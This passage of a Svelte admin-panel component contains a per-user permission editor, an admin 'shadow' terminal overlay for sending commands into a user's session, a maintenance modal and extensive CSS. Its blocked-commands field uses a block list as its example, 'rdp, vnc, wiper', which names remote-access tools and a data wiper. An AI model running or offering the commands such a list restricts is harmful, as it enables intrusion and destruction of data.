
            <!-- Blocked Commands -->
            <div class="perm-group">
              <h5 class="pg-title">BLOCKED COMMANDS</h5>
              <p class="pg-hint">Comma-separated list of commands this user cannot run</p>
              <input type="text" class="full-input" value={(permEdit.blocked_commands || []).join(', ')}
                     on:input={(e) => setPermVal('blocked_commands', e.target.value.split(',').map(s => s.trim()).filter(Boolean))}
                     placeholder="e.g. rdp, vnc, wiper" />
            </div>

            <!-- Save / Reset -->
            <div class="perm-footer">
              <button class="tbtn tbtn-primary" on:click={savePerm} disabled={permSaving || !permDirty}>
                {permSaving ? 'SAVING...' : 'SAVE PERMISSIONS'}
              </button>
              <button class="tbtn" on:click={resetPerm} disabled={permSaving}>RESET TO TIER DEFAULTS</button>
            </div>
          </div>
        {/if}
      {/if}
    </div>
    </div>
  {/if}

  <!-- ═══════════════ SPOKES ═══════════════ -->
  {#if adminSection === 'spokes'}
  <AdminSpokes {closeWizard} {error} {health} {loadSpokes} {openWizard} {spokeDisconnect} {spokeDrain} {spokesExpanded} {spokesList} {spokesLoading} {toggleSpokeExpand} {wizCopyConfig} {wizDownloadEnv} {wizError} bind:wizLabel {wizLoading} {wizOpen} {wizRegister} {wizResult} {wizStep} bind:wizUrl   />
  {/if}

  {#if watchSession}
    <div class="watch-overlay" on:click|self={closeWatch}>
      <div class="watch-panel">
        <div class="watch-header">
          <span class="watch-title">{watchMode === 'shadow' ? 'SHADOW' : 'WATCH'} — {watchSession}</span>
          <span class="watch-mode-badge" class:watch-shadow={watchMode === 'shadow'}>{watchMode?.toUpperCase()}</span>
          <button class="tbtn tbtn-sm" on:click={closeWatch}>CLOSE</button>
        </div>
        <div class="watch-term" bind:this={watchTermEl}></div>
        {#if watchMode === 'shadow'}
          <form class="watch-input-row" on:submit|preventDefault={sendShadowCmd}>
            <input type="text" class="watch-input" bind:value={watchShadowInput} placeholder="Type command..." autofocus />
            <button type="submit" class="tbtn tbtn-sm">SEND</button>
          </form>
        {/if}
      </div>
    </div>
  {/if}

  <!-- Toast notifications -->
  {#if toasts.length > 0}
  <div class="toast-container">
    {#each toasts as t (t.id)}
      <div class="admin-toast admin-toast-{t.level}">
        <span class="toast-msg">{t.msg}</span>
        <button class="toast-close" on:click={() => toasts = toasts.filter(x => x.id !== t.id)}>×</button>
      </div>
    {/each}
  </div>
  {/if}
</div>

{#if confirmModal}
<div class="confirm-overlay" on:click|self={() => _resolveConfirm(false)}>
  <div class="confirm-dialog">
    <h4 class="confirm-title">{confirmModal.title}</h4>
    <p class="confirm-msg">{confirmModal.message}</p>
    <div class="confirm-actions">
      <button class="tbtn" on:click={() => _resolveConfirm(false)}>CANCEL</button>
      <button class="tbtn" class:tbtn-danger={confirmModal.danger} on:click={() => _resolveConfirm(true)}>
        {confirmModal.confirmLabel || 'CONFIRM'}
      </button>
    </div>
  </div>
</div>
{/if}


{#if maintModalOpen}
<div class="confirm-overlay" on:click|self={() => maintModalOpen = false}>
  <div class="confirm-dialog" style="max-width:480px">
    <h4 class="confirm-title">ENABLE MAINTENANCE MODE</h4>
    <p class="confirm-msg">Non-admin users will be blocked with a 503 and your message below. Admin and owner accounts are unaffected.</p>
    <div style="display:flex;flex-direction:column;gap:4px;margin-bottom:1.25rem">
      <span class="bulk-label">MAINTENANCE MESSAGE (optional)</span>
      <input type="text" class="bulk-input" style="width:100%;box-sizing:border-box"
        bind:value={maintNewMsg}
        placeholder="Back soon — scheduled maintenance in progress" />
    </div>
    <div class="confirm-actions">
      <button class="tbtn" on:click={() => maintModalOpen = false}>CANCEL</button>
      <button class="tbtn tbtn-danger" on:click={enableMaintenance} disabled={maintSaving}>
        {maintSaving ? 'ENABLING…' : 'ENABLE'}
      </button>
    </div>
  </div>
</div>
{/if}

<style>
  /* ── Layout ── */
  .admin-layout { display: flex; flex: 1; min-height: 0; overflow: hidden; }

  /* ── Sidebar ── */
  .admin-nav { width: 188px; flex-shrink: 0; border-right: 1px solid var(--border); background: var(--bg); display: flex; flex-direction: column; overflow-y: auto; padding-bottom: 1rem; }
  .admin-nav-brand { padding: 1rem 1rem 0.75rem; font-family: var(--mono); font-size: 0.58rem; font-weight: 700; letter-spacing: 0.22em; color: var(--accent); text-transform: uppercase; border-bottom: 1px solid var(--border); margin-bottom: 0.5rem; }
  .admin-nav-stats { display: flex; flex-direction: column; gap: 0.3rem; padding: 0.5rem 0.75rem 0.75rem; border-bottom: 1px solid var(--border); margin-bottom: 0.5rem; }
  .admin-nav-stat { display: flex; align-items: center; justify-content: space-between; font-family: var(--mono); font-size: 0.68rem; color: var(--text-3); padding: 2px 0; }
  .admin-nav-stat strong { font-size: 0.78rem; color: var(--text); font-weight: 600; }
  .nav-group-label { font-family: var(--mono); font-size: 0.57rem; letter-spacing: 0.18em; color: var(--text-3); padding: 0.65rem 1rem 0.2rem; text-transform: uppercase; opacity: 0.6; }
  .admin-nav-btn { display: flex; align-items: center; gap: 0.45rem; padding: 0.42rem 1rem; font-family: var(--mono); font-size: 0.71rem; font-weight: 500; color: var(--text-2); background: transparent; border: none; border-left: 2px solid transparent; cursor: pointer; text-align: left; width: 100%; letter-spacing: 0.04em; transition: color 0.1s, background 0.1s, border-color 0.1s; }
  .admin-nav-btn:hover { color: var(--text); background: rgba(255,255,255,0.03); }
  .admin-nav-btn.active { color: var(--accent); border-left-color: var(--accent); background: var(--accent-dim); }
  .nav-icon { font-size: 0.75rem; opacity: 0.7; }
  .nav-filter-dot { font-size: 0.5rem; color: #f0a000; margin-left: 4px; vertical-align: middle; }
  .nav-action-msg { margin: 0.75rem; padding: 0.4rem 0.6rem; background: rgba(74,222,128,0.08); border: 1px solid rgba(74,222,128,0.2); border-radius: 4px; font-family: var(--mono); font-size: 0.65rem; color: var(--green); word-break: break-word; }
  .nav-error-msg { margin: 0.75rem; padding: 0.4rem 0.6rem; background: rgba(239,68,68,0.08); border: 1px solid rgba(239,68,68,0.2); border-radius: 4px; font-family: var(--mono); font-size: 0.65rem; color: var(--red); word-break: break-word; }

  /* ── Main content ── */
  .admin-main { flex: 1; overflow-y: auto; padding: 1.5rem 1.75rem; }
  .stats-row { display: flex; flex-wrap: wrap; gap: 1rem; margin-bottom: 1.5rem; }
  .stat-card { background: transparent; border: none; border-right: 1px solid var(--border); border-radius: 0; padding: 1rem 1.5rem; text-align: center; min-width: 100px; }
  .stat-card:last-child { border-right: none; }
  .health-banner { display: flex; align-items: center; gap: 0.4rem; padding: 0.3rem 1rem; background: var(--bg-2); border-bottom: 1px solid var(--border); flex-shrink: 0; }
  .hb-chip { font-family: var(--mono); font-size: 0.6rem; font-weight: 700; letter-spacing: 0.08em; padding: 2px 8px; border-radius: 3px; border: 1px solid currentColor; }
  .hb-ok { color: var(--green); border-color: rgba(74,222,128,0.4); background: rgba(74,222,128,0.06); }
  .hb-warn { color: var(--amber); border-color: rgba(251,191,36,0.4); background: rgba(251,191,36,0.06); }
  .hb-err { color: var(--red); border-color: rgba(239,68,68,0.4); background: rgba(239,68,68,0.06); }
  .hb-neutral { color: var(--text-3); border-color: var(--border); background: transparent; }
  .stat-card-click { cursor: pointer; transition: background 0.15s; }
  .stat-card-click:hover { background: var(--bg-3); }
  .stat-delta { display: block; font-size: 0.6rem; font-family: var(--mono); margin-top: 2px; color: var(--text-3); }
  .stat-delta-up { color: var(--green); }
  .stat-delta-dn { color: var(--red); }
  .quick-actions { display: flex; align-items: center; gap: 0.5rem; padding: 0.5rem 1rem; border-top: 1px solid var(--border); flex-shrink: 0; }
  .quick-action-msg { font-family: var(--mono); font-size: 0.68rem; color: var(--green); margin-left: 0.5rem; }
  .user-search-bar { display: flex; align-items: center; gap: 0.5rem; padding: 0.5rem 0.75rem; border-bottom: 1px solid var(--border); flex-shrink: 0; }
  .user-search-input { flex: 1; max-width: 320px; }
  .user-search-count { font-family: var(--mono); font-size: 0.65rem; color: var(--text-3); }
  .anomaly-filter-chk { margin-left: 0.5rem; color: var(--amber) !important; }
  .audit-anom-stripe { width: 4px; padding: 0; }
  .audit-row-warn td { background: rgba(251,191,36,0.03); }
  .audit-row-danger td { background: rgba(239,68,68,0.05); }
  .stat-val { display: block; font-family: var(--mono); font-size: 1.5rem; font-weight: 700; color: var(--text); }
  .stat-label { display: block; font-family: var(--mono); font-size: 0.6rem; font-weight: 700; letter-spacing: 0.12em; color: var(--text-3); margin-top: 0.2rem; }
  .dash-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(220px, 1fr)); gap: 1rem; margin-bottom: 1.5rem; }
  .dash-card { border: 1px solid var(--border); padding: 1rem; }
  .dash-card-title { font-family: var(--mono); font-size: 0.6rem; font-weight: 700; letter-spacing: 0.12em; color: var(--text-3); margin: 0 0 0.75rem 0; }
  .online-dot { display: inline-block; width: 6px; height: 6px; border-radius: 50%; background: var(--green); margin-right: 5px; vertical-align: middle; box-shadow: 0 0 4px var(--green); }
  .online-role { font-size: 0.58rem; color: var(--text-3); font-family: var(--mono); margin-left: 4px; text-transform: uppercase; }
  .dash-empty { font-size: 0.72rem; color: var(--text-3); margin: 0; }
  .dash-kv-list { display: flex; flex-direction: column; gap: 0.35rem; }
  .dash-kv-row { display: flex; justify-content: space-between; align-items: baseline; }
  .dash-kv-label { font-family: var(--mono); font-size: 0.7rem; color: var(--text-2); }
  .dash-kv-val { font-family: var(--mono); font-size: 0.8rem; font-weight: 700; color: var(--text); font-variant-numeric: tabular-nums; }
  .dash-empty { font-family: var(--mono); font-size: 0.7rem; color: var(--text-3); }
  .section { margin-bottom: 2rem; padding-top: 1rem; border-top: 1px solid var(--border); }
  .section-title { font-family: var(--mono); font-size: 0.72rem; font-weight: 700; letter-spacing: 0.12em; color: var(--text-2); margin-bottom: 0.8rem; }
  .form-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(220px, 1fr)); gap: 0.6rem; margin-bottom: 0.8rem; }
  .form-field label { display: block; font-family: var(--mono); font-size: 0.58rem; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); margin-bottom: 0.25rem; text-transform: uppercase; }
  .license-output { margin-top: 1rem; padding: 0.8rem; background: var(--bg-3); border: 1px solid var(--border); border-radius: 6px; }
  .license-output label { display: block; font-family: var(--mono); font-size: 0.58rem; font-weight: 700; letter-spacing: 0.1em; color: var(--green); margin-bottom: 0.4rem; }
  .key-row { display: flex; align-items: center; gap: 0.5rem; }
  .license-key { flex: 1; font-family: var(--mono); font-size: 0.68rem; color: var(--text); word-break: break-all; background: var(--bg); padding: 0.4rem 0.6rem; border-radius: 4px; border: 1px solid var(--border); max-height: 80px; overflow-y: auto; }
  .action-msg { font-family: var(--mono); font-size: 0.72rem; color: var(--green); margin-bottom: 1rem; padding: 0.4rem 0.7rem; background: rgba(61, 153, 112, 0.1); border: 1px solid rgba(61, 153, 112, 0.3); border-radius: 5px; }
  .users-table-wrap { overflow-x: auto; }
  .users-table { width: 100%; border-collapse: collapse; font-family: var(--mono); font-size: 0.72rem; }
  .users-table th { text-align: left; font-size: 0.6rem; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); padding: 0.5rem 0.6rem; border-bottom: 1px solid var(--border); }
  .users-table td { padding: 0.5rem 0.6rem; border-bottom: 1px solid #1e1e1e; color: var(--text); }
  .user-name { font-weight: 600; }
  .discord-cell { color: var(--text-2); font-size: 0.65rem; }
  .role-select { background: transparent; border: 1px solid var(--border); color: var(--text-2); font-family: var(--mono); font-size: 0.65rem; padding: 2px 6px; border-radius: 4px; cursor: pointer; transition: all 0.12s; }
  .role-select option { background: #0a0e14; color: var(--text); }
  .role-select:hover { border-color: var(--text-3); color: var(--text); }
  .role-elevated { color: var(--amber); border-color: rgba(250, 204, 21, 0.3); }
  .lic-status { font-weight: 600; }
  .active { color: var(--green); }
  .expired { color: var(--red); }
  .date-cell { color: var(--text-2); }
  .num-cell { text-align: center; }
  .actions-cell { white-space: nowrap; }
  .actions-cell .tbtn { margin-right: 0.3rem; }
  .tbtn-warn { color: var(--amber); border-color: rgba(160, 120, 48, 0.3); }
  .tbtn-warn:hover { color: var(--amber); border-color: rgba(160, 120, 48, 0.6); background: rgba(160, 120, 48, 0.08); }
  .tbtn-danger { color: var(--red); border-color: rgba(192, 64, 64, 0.3); }
  .tbtn-danger:hover { color: var(--red); border-color: rgba(192, 64, 64, 0.6); background: rgba(192, 64, 64, 0.08); }
  .extend-inline { display: flex; align-items: center; gap: 0.3rem; }
  .msg-err { font-family: var(--mono); font-size: 0.72rem; color: var(--red); }

  /* User row clickable */
  .user-row { cursor: pointer; transition: background 0.1s; }
  .user-row:hover { background: rgba(255,255,255,0.03); }
  .row-selected { background: rgba(255,255,255,0.05) !important; }
  .row-bulk-selected { background: rgba(251,191,36,0.06) !important; }
  .chk-col { width: 28px; text-align: center; }
  .chk-col input { width: 14px; height: 14px; accent-color: #fbbf24; cursor: pointer; }

  /* Shared bulk action bar */
  .bulk-bar { display: flex; align-items: center; gap: 0.4rem; padding: 0.4rem 0.75rem; background: rgba(251,191,36,0.06); border: 1px solid rgba(251,191,36,0.2); border-radius: 4px; margin-bottom: 0.5rem; }
  .bulk-count { font-family: var(--mono); font-size: 0.68rem; font-weight: 600; color: #fbbf24; margin-right: 0.25rem; }

  /* Bulk user ops bar */
  .bulk-users-bar { display: flex; align-items: center; gap: 8px; margin-bottom: 8px; padding: 6px 10px; border: 1px solid rgba(251,191,36,0.25); border-radius: 4px; background: rgba(251,191,36,0.05); font-size: 11px; }
  .bulk-users-count { color: #fbbf24; font-weight: 700; font-family: var(--mono); letter-spacing: 0.05em; }
  .bulk-users-select { background: #141414; border: 1px solid rgba(255,255,255,0.12); border-radius: 3px; color: #ccc; font-size: 11px; padding: 3px 8px; outline: none; cursor: pointer; font-family: var(--mono); }
  .bulk-users-days { width: 60px; background: #141414; border: 1px solid rgba(255,255,255,0.12); border-radius: 3px; color: #ccc; font-size: 11px; padding: 3px 6px; outline: none; font-family: var(--mono); }

  /* Detail Panel */
  .detail-overlay { position: fixed; inset: 0; background: rgba(0,0,0,0.7); display: flex; align-items: flex-start; justify-content: center; z-index: 1000; overflow-y: auto; padding: 2rem 1rem; }
  .detail-panel { width: min(1100px, 96vw); padding: 1.2rem; border: 1px solid var(--border); border-radius: 6px; background: var(--bg); flex-shrink: 0; }
  .detail-header { margin-bottom: 1rem; }
  .detail-title-row { display: flex; align-items: center; gap: 0.6rem; }
  .detail-title { font-family: var(--mono); font-size: 0.9rem; font-weight: 700; color: var(--text); margin: 0; }
  .detail-role { font-family: var(--mono); font-size: 0.6rem; font-weight: 700; padding: 2px 7px; border: 1px solid var(--border); border-radius: 4px; color: var(--text-2); }
  .detail-role.role-elevated { color: var(--amber); border-color: rgba(250,204,21,0.3); }
  .detail-status { font-family: var(--mono); font-size: 0.6rem; font-weight: 700; padding: 2px 7px; border-radius: 4px; }
  .st-active { color: var(--green); background: rgba(61,153,112,0.1); }
  .st-suspended { color: var(--amber); background: rgba(250,204,21,0.1); }
  .st-disabled { color: var(--red); background: rgba(239,68,68,0.1); }
  .st-expired { color: var(--red); background: rgba(239,68,68,0.1); }
  .detail-close { margin-left: auto; }

  /* Detail Sections */
  .detail-section { padding: 0.8rem 0; border-top: 1px solid var(--border); }
  .ds-title { font-family: var(--mono); font-size: 0.62rem; font-weight: 700; letter-spacing: 0.12em; color: var(--text-3); margin: 0 0 0.6rem; }
  .ds-title-row { display: flex; align-items: center; justify-content: space-between; margin-bottom: 0.5rem; }
  .ds-title-row .ds-title { margin-bottom: 0; }
  .set-pw-form { display: flex; flex-direction: column; gap: 0.4rem; margin-bottom: 0.4rem; }
  .set-pw-input { width: 100% !important; padding: 0.35rem 0.5rem !important; background: var(--bg) !important; border: 1px solid var(--border) !important; border-radius: 4px !important; color: var(--text) !important; font-family: var(--mono) !important; font-size: 0.78rem !important; box-sizing: border-box !important; }
  .set-pw-input:focus { outline: none !important; border-color: var(--accent) !important; }
  .set-pw-err { font-size: 0.75rem; color: var(--red); margin: 0.2rem 0 0; }
  .set-pw-ok { font-size: 0.75rem; color: var(--green); margin: 0.2rem 0 0; }

  /* 2FA section */
  .tfa-chip { display: inline-block; font-size: 0.6rem; font-family: var(--mono); padding: 1px 5px; border-radius: 3px; font-weight: 700; letter-spacing: 0.04em; }
  .tfa-ok { background: rgba(0,200,80,0.15); color: var(--green); }
  .tfa-warn { background: rgba(255,160,0,0.15); color: #f0a000; }
  .tfa-off { background: rgba(128,128,128,0.15); color: var(--text-3); }
  .tfa-info { margin: 4px 0; }
  .tfa-detail { font-size: 0.7rem; color: var(--text-2); }
  .tfa-actions { display: flex; gap: 6px; flex-wrap: wrap; margin-top: 6px; }
  .tfa-msg { font-size: 0.72rem; color: var(--green); margin: 4px 0 0; }
  .info-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(200px, 1fr)); gap: 0.4rem; }
  .info-item { display: flex; flex-direction: column; gap: 0.1rem; }
  .info-label { font-family: var(--mono); font-size: 0.55rem; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); text-transform: uppercase; }
  .info-val { font-family: var(--mono); font-size: 0.72rem; color: var(--text); }
  .mono { font-variant-numeric: tabular-nums; }
  .tier-badge { text-transform: uppercase; }
  .status-actions { display: flex; align-items: center; gap: 0.4rem; margin-top: 0.6rem; flex-wrap: wrap; }
  .status-saving { font-size: 0.7rem; color: var(--muted, #888); font-style: italic; }
  .status-result { font-size: 0.72rem; color: var(--green, #3d9970); padding: 0.1rem 0.4rem; border-radius: 3px; background: rgba(61,153,112,0.1); }
  .status-result.status-err { color: var(--red, #e74c3c); background: rgba(231,76,60,0.1); }
  .grant-lic-form { display: flex; align-items: center; gap: 0.5rem; flex-wrap: wrap; margin-bottom: 0.5rem; }
  .builds-pagination { display: flex; align-items: center; gap: 0.6rem; padding: 0.5rem 0 0.25rem; }
  .page-info { font-size: 0.72rem; color: var(--muted, #888); }
  .tbtn-xs { font-size: 0.65rem; padding: 0.1rem 0.4rem; }
  .tbtn-primary { color: var(--green) !important; border-color: rgba(61,153,112,0.4) !important; }
  .tbtn-primary:hover:not(:disabled) { background: rgba(61,153,112,0.1) !important; border-color: rgba(61,153,112,0.7) !important; }

  /* Mini tables */
  .mini-table-wrap { overflow-x: auto; }
  .mini-table { width: 100%; border-collapse: collapse; font-family: var(--mono); font-size: 0.68rem; }
  .mini-table th { text-align: left; font-size: 0.55rem; font-weight: 700; letter-spacing: 0.08em; color: var(--text-3); padding: 0.3rem 0.5rem; border-bottom: 1px solid var(--border); }
  .mini-table td { padding: 0.3rem 0.5rem; border-bottom: 1px solid rgba(255,255,255,0.04); color: var(--text-2); }
  .mods-cell { max-width: 200px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .geo-cell { color: var(--text-2); font-size: 0.62rem; }
  .lh-suspicious td { background: rgba(255, 160, 0, 0.08); }
  .lh-suspicious .mono { color: #f0a000; font-weight: 600; }
  .lh-device { color: var(--text-2); font-size: 0.68rem; max-width: 90px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
  .lh-footer { display: flex; align-items: center; gap: 0.5rem; margin-top: 4px; }
  .lh-count { color: var(--text-3); font-size: 0.65rem; }
  .ds-loading { color: var(--text-3); font-weight: 400; font-size: 0.7rem; }

  /* Activity */
  .activity-list { max-height: 400px; overflow-y: auto; }
  .activity-more { display: block; margin-top: 6px; width: 100%; }
  .activity-row { display: flex; gap: 0.6rem; padding: 0.25rem 0; font-family: var(--mono); font-size: 0.65rem; border-bottom: 1px solid rgba(255,255,255,0.03); }
  .activity-time { color: var(--text-3); flex-shrink: 0; }
  .activity-action { color: var(--text); font-weight: 600; }
  .activity-meta { color: var(--text-3); }

  /* Notes */
  .note-card { padding: 0.5rem; margin-bottom: 0.4rem; border: 1px solid rgba(255,255,255,0.06); border-radius: 4px; }
  .note-meta { display: flex; align-items: center; gap: 0.5rem; margin-bottom: 0.25rem; }
  .note-author { font-family: var(--mono); font-size: 0.62rem; font-weight: 600; color: var(--text-2); }
  .note-time { font-family: var(--mono); font-size: 0.58rem; color: var(--text-3); }
  .note-del { margin-left: auto; padding: 1px 5px !important; font-size: 0.6rem !important; }
  .note-text { font-family: var(--mono); font-size: 0.7rem; color: var(--text); white-space: pre-wrap; }
  .note-add { display: flex; gap: 0.4rem; margin-top: 0.5rem; }
  .note-add input { flex: 1; }

  /* Permission Editor */
  .perm-editor { padding-bottom: 1.5rem; }
  .perm-header { display: flex; align-items: center; gap: 0.6rem; margin-bottom: 0.5rem; }
  .perm-header .ds-title { margin-bottom: 0; }
  .perm-badge-custom { font-family: var(--mono); font-size: 0.55rem; font-weight: 700; padding: 2px 6px; border-radius: 3px; color: var(--amber); background: rgba(250,204,21,0.1); }
  .perm-badge-tier { font-family: var(--mono); font-size: 0.55rem; font-weight: 700; padding: 2px 6px; border-radius: 3px; color: var(--text-3); background: rgba(255,255,255,0.05); }
  .perm-msg { font-family: var(--mono); font-size: 0.68rem; padding: 0.3rem 0.6rem; margin-bottom: 0.6rem; border-radius: 4px; color: var(--red); background: rgba(239,68,68,0.1); border: 1px solid rgba(239,68,68,0.2); }
  .perm-msg-ok { color: var(--green) !important; background: rgba(61,153,112,0.1) !important; border-color: rgba(61,153,112,0.2) !important; }
  .perm-row { display: flex; align-items: center; gap: 0.6rem; margin-bottom: 0.8rem; }
  .perm-label { font-family: var(--mono); font-size: 0.58rem; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); }
  .perm-actions { display: flex; gap: 0.3rem; }
  .perm-tpl-row { flex-wrap: wrap; }
  .perm-group { margin-bottom: 1rem; }
  .pg-title { font-family: var(--mono); font-size: 0.58rem; font-weight: 700; letter-spacing: 0.1em; color: var(--text-2); margin: 0 0 0.15rem; }
  .pg-hint { font-family: var(--mono); font-size: 0.55rem; color: var(--text-3); margin: 0 0 0.5rem; }

  /* Module chips */
  .mod-grid, .chip-row { display: flex; flex-wrap: wrap; gap: 0.3rem; }
  .mod-chip { font-family: var(--mono); font-size: 0.65rem; padding: 3px 10px; border: 1px solid var(--border); border-radius: 4px; background: transparent; color: var(--text-2); cursor: pointer; transition: all 0.12s; display: flex; align-items: center; gap: 0.3rem; }
  .mod-chip:hover { border-color: var(--text-3); }
  .mc-icon { font-size: 0.55rem; }
  .mc-allowed { color: var(--green); border-color: rgba(61,153,112,0.5); background: rgba(61,153,112,0.1); }
  .mc-blocked { color: var(--red); border-color: rgba(239,68,68,0.4); background: rgba(239,68,68,0.08); opacity: 0.85; }
  .mc-forced { color: #a78bfa; border-color: rgba(167,139,250,0.4); background: rgba(167,139,250,0.08); }
  .mc-sub { margin-left: 1rem; border-style: dashed; opacity: 0.9; }
  .mc-off { color: var(--text-3); opacity: 0.45; }
  .ports-editor { display: flex; flex-direction: column; gap: 6px; }
  .port-chip { display: inline-flex; align-items: center; gap: 4px; font-family: var(--mono); font-size: 11px; font-weight: 600; padding: 2px 8px; border: 1px solid var(--border); color: var(--text); font-variant-numeric: tabular-nums; }
  .port-remove { background: none; border: none; color: #ef4444; cursor: pointer; font-size: 14px; padding: 0; line-height: 1; }
  .port-add-row { display: flex; gap: 6px; align-items: center; }
  .port-input { background: transparent !important; border: 1px solid var(--border) !important; color: var(--text) !important; font-family: var(--mono) !important; font-size: 11px !important; padding: 3px 6px !important; width: 100px !important; }
  .port-input::placeholder { color: rgba(255,255,255,0.25) !important; }

  /* Limits */
  .limit-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(180px, 1fr)); gap: 0.5rem; }
  .limit-row { display: flex; flex-direction: column; gap: 0.15rem; }
  .limit-row label { font-family: var(--mono); font-size: 0.55rem; font-weight: 700; letter-spacing: 0.08em; color: var(--text-3); }
  .limit-row input { width: 100%; box-sizing: border-box; }

  /* Feature flags */
  .flag-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(160px, 1fr)); gap: 0.3rem; }
  .flag-toggle { display: flex; align-items: center; gap: 0.4rem; font-family: var(--mono); font-size: 0.65rem; color: var(--text-2); cursor: pointer; }
  .flag-toggle input[type="checkbox"] { accent-color: var(--green); }

  /* Full-width input */
  .full-input { width: 100% !important; box-sizing: border-box !important; }

  /* Perm footer */
  .perm-footer { display: flex; gap: 0.5rem; margin-top: 1rem; padding-top: 0.8rem; border-top: 1px solid var(--border); }
  .empty-msg { font-family: var(--mono); font-size: 0.7rem; color: var(--text-3); }

  /* Kill Switch */
  .kill-switch-row { display: flex; justify-content: flex-end; margin-bottom: 1rem; }
  .kill-btn { font-family: var(--mono); font-size: 0.65rem; font-weight: 700; letter-spacing: 0.1em; padding: 0.4rem 1rem; background: transparent; border: 1px solid rgba(239,68,68,0.4); color: var(--red); border-radius: 4px; cursor: pointer; transition: all 0.15s; }
  .kill-btn:hover { background: rgba(239,68,68,0.1); border-color: rgba(239,68,68,0.7); }
  .kill-overlay { position: fixed; inset: 0; background: rgba(0,0,0,0.7); display: flex; align-items: center; justify-content: center; z-index: 1000; }
  .kill-dialog { background: var(--bg); border: 1px solid rgba(239,68,68,0.4); border-radius: 8px; padding: 1.5rem; max-width: 500px; width: 90%; }
  .kill-title { font-family: var(--mono); font-size: 0.8rem; font-weight: 700; letter-spacing: 0.12em; color: var(--red); margin: 0 0 0.6rem; }
  .kill-warn { font-family: var(--mono); font-size: 0.68rem; color: var(--text-2); margin: 0 0 1rem; line-height: 1.5; }
  .kill-mode { margin-bottom: 1rem; }
  .kill-mode-label { font-family: var(--mono); font-size: 0.55rem; font-weight: 700; letter-spacing: 0.1em; color: var(--text-3); display: block; margin-bottom: 0.4rem; }
  .kill-mode-options { display: flex; flex-direction: column; gap: 0.4rem; }
  .kill-radio { display: flex; align-items: flex-start; gap: 0.4rem; font-family: var(--mono); font-size: 0.68rem; color: var(--text-2); cursor: pointer; }
  .kill-radio input { margin-top: 2px; accent-color: var(--red); }
  .kill-radio strong { color: var(--text); }
  .kill-confirm { margin-bottom: 1rem; }
  .kill-confirm input { width: 100%; box-sizing: border-box; }
  .kill-result { font-family: var(--mono); font-size: 0.68rem; padding: 0.4rem 0.6rem; border-radius: 4px; margin-bottom: 0.8rem; }
  .kill-result-err { color: var(--red); background: rgba(239,68,68,0.1); border: 1px solid rgba(239,68,68,0.2); }
  .kill-result-ok { color: var(--green); background: rgba(61,153,112,0.1); border: 1px solid rgba(61,153,112,0.2); }
  .kill-actions { display: flex; gap: 0.5rem; }
  .kill-exec-btn { font-family: var(--mono); font-size: 0.68rem; font-weight: 700; padding: 0.4rem 1rem; background: rgba(239,68,68,0.15); border: 1px solid rgba(239,68,68,0.5); color: var(--red); border-radius: 5px; cursor: pointer; transition: all 0.15s; }
  .kill-exec-btn:hover:not(:disabled) { background: rgba(239,68,68,0.25); border-color: rgba(239,68,68,0.8); }
  .kill-exec-btn:disabled { opacity: 0.4; cursor: not-allowed; }

  /* Activity Feed */
  .activity-header { display: flex; align-items: center; gap: 12px; margin-bottom: 8px; flex-wrap: wrap; }
  .activity-header .section-title { margin: 0; }
  .activity-search { flex: 1; min-width: 140px; max-width: 260px; background: rgba(255,255,255,0.04); border: 1px solid rgba(255,255,255,0.1); color: #ccc; padding: 4px 8px; border-radius: 3px; font-size: 12px; font-family: inherit; }
  .activity-search::placeholder { color: rgba(255,255,255,0.25); }
  .af-type-chips { display: flex; gap: 4px; flex-wrap: wrap; }
  .af-chip { font-family: var(--mono); font-size: 10px; font-weight: 600; letter-spacing: 0.08em; padding: 2px 8px; border: 1px solid var(--border); background: transparent; color: var(--text-3); cursor: pointer; transition: all 0.15s; }
  .af-chip:hover { color: var(--text); border-color: var(--text-3); }
  .af-chip-active { background: rgba(255,255,255,0.08); color: var(--text); border-color: var(--text-2); }
  .activity-feed { max-height: 420px; overflow-y: auto; display: flex; flex-direction: column; gap: 2px; }
  .af-row { display: flex; align-items: center; gap: 8px; padding: 4px 8px; font-size: 12px; border-radius: 3px; background: rgba(255,255,255,0.02); flex-wrap: wrap; }
  .af-row:hover { background: rgba(255,255,255,0.05); }
  .af-time { color: rgba(255,255,255,0.3); min-width: 130px; font-variant-numeric: tabular-nums; }
  .af-user { color: #8b9dc3; min-width: 80px; font-weight: 500; }
  .af-action { padding: 1px 6px; border-radius: 3px; font-weight: 600; font-size: 11px; text-transform: uppercase; background: rgba(255,255,255,0.06); color: rgba(255,255,255,0.5); }
  .af-sev-ok { background: rgba(52,211,153,0.12); color: #34d399; }
  .af-sev-info { background: rgba(96,165,250,0.12); color: #60a5fa; }
  .af-sev-warn { background: rgba(251,191,36,0.12); color: #fbbf24; }
  .af-sev-danger { background: rgba(239,68,68,0.12); color: #ef4444; }
  .af-sev-muted { background: rgba(255,255,255,0.04); color: rgba(255,255,255,0.45); }
  .af-meta { color: rgba(255,255,255,0.2); font-size: 11px; font-family: monospace; }
  .af-detail { color: rgba(255,255,255,0.35); font-size: 11px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; max-width: 250px; }
  .af-clickable { cursor: pointer; }
  .af-clickable:hover { text-decoration: underline; }
  .af-live { border-left: 2px solid #34d399; }
  .af-live-dot { width: 6px; height: 6px; border-radius: 50%; background: #34d399; flex-shrink: 0; animation: af-pulse 2s ease-in-out infinite; }
@keyframes af-pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.3; } }
  .live-dot-pulse { display: inline-block; width: 7px; height: 7px; border-radius: 50%; background: #34d399; animation: af-pulse 2s ease-in-out infinite; }

  /* Session Map */
  .map-wrap { position: relative; border-radius: 4px; overflow: hidden; border: 1px solid rgba(255,255,255,0.08); background: #0d1117; height: 340px; }
  .gl-basemap { position: absolute; inset: 0; }
  .session-map { position: absolute; inset: 0; width: 100%; height: 100%; }
  :global(.session-map .leaflet-container),
  :global(.session-map.leaflet-container) { background: transparent !important; }
